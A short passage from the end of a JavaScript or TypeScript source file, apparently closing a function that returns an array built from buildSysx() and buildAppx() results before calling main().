    ...buildSysx(),
    ...buildAppx(),
  ];
}

main();
